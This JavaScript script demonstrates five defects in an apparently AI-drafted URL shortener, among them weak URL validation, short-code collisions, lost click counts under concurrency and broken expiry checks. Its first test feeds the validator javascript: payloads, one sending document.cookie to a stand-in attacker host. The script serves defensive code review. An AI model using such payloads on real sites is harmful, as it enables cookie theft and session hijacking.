const { generateCode, isValidUrl, createLink, handleRedirect } = require("./ai-draft-shortener.js");
const log = (s = "") => console.log(s);

// A fake async datastore that mimics MongoDB read/write latency.
function makeDb() {
  const rows = [];
  return {
    rows,
    async insert(doc) { await tick(); rows.push({ ...doc }); },
    async findOne(q) { await tick(); const r = rows.find((x) => x.code === q.code); return r ? { ...r } : null; },
    async save(doc) { await tick(); const i = rows.findIndex((x) => x.code === doc.code); rows[i] = { ...doc }; },
  };
}
const tick = () => new Promise((r) => setTimeout(r, 1));

(async () => {
  log("DEFECT 1 - URL validation is a substring guess, not a parse");
  const cases = ["javascript:alert(document.cookie)", "javascript:fetch('https://evil.example/'+document.cookie)",
                 "http://localhost:3000/admin", "https://intranet/reports", "ftp://files.example.com/x"];
  cases.forEach((u) => log(`   isValidUrl(${JSON.stringify(u)}) = ${isValidUrl(u)}`));
  log("   -> javascript: payloads PASS (stored redirect target an attacker controls),");
  log("      while legitimate dot-free hosts FAIL. The check never parses the scheme.");

  log("\nDEFECT 2 - short codes collide, and nothing checks for it");
  const seen = new Set(); let collisions = 0;
  for (let i = 0; i < 200000; i++) { const c = generateCode(); if (seen.has(c)) collisions++; else seen.add(c); }
  log(`   200000 generated codes -> ${collisions} collisions, ${seen.size} unique`);
  const lens = {};
  for (let i = 0; i < 200000; i++) { const l = generateCode().length; lens[l] = (lens[l] || 0) + 1; }
  log(`   sample codes: ${[...Array(6)].map(() => generateCode()).join(", ")}`);
  log(`   code length distribution: ${Object.entries(lens).map(([k, v]) => k + " chars x" + v).join(", ")}`);
  log("   -> createLink never queries for an existing code, so a collision silently overwrites a link.");

  log("\nDEFECT 3 - click counter loses updates under concurrency (read-modify-write)");
  const db = makeDb();
  await createLink(db, "https://example.com/page", null);
  const code = db.rows[0].code;
  await Promise.all([...Array(50)].map(() => handleRedirect(db, code)));
  log(`   50 concurrent redirects -> clicks recorded = ${db.rows[0].clicks} (expected 50)`);

  log("\nDEFECT 4 - expiry comparison mixes types");
  const db2 = makeDb();
  await createLink(db2, "https://example.com/promo", new Date("2020-01-01"));
  log(`   expired link (2020) returns status ${(await handleRedirect(db2, db2.rows[0].code)).status} (expected 410)`);
  const db3 = makeDb();
  await createLink(db3, "https://example.com/promo", "2020-01-01T00:00:00.000Z");
  log(`   same date as an ISO string returns status ${(await handleRedirect(db3, db3.rows[0].code)).status} (expected 410)`);

  log("\nDEFECT 5 - no normalisation or length cap");
  log(`   isValidUrl("HTTP://Example.COM/") = ${isValidUrl("HTTP://Example.COM/")} (stored verbatim, duplicates every variant)`);
  log(`   isValidUrl("a".repeat(50000) + ".com") = ${isValidUrl("a".repeat(50000) + ".com")} (no maximum length)`);
})();
